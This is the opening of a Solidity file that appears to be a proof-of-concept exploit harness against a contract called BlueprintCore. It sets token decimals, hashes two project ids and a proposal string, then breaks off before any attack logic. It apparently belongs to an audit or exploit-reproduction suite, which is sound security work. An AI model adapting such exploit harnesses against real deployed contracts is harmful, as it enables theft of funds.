// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../src/BlueprintCore.sol";

contract Exploit_509_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        bytes32 pidA = keccak256("projectA");
        bytes32 pidB = keccak256("projectB");
        string memory proposal = "base64Proposal";
        string memory url =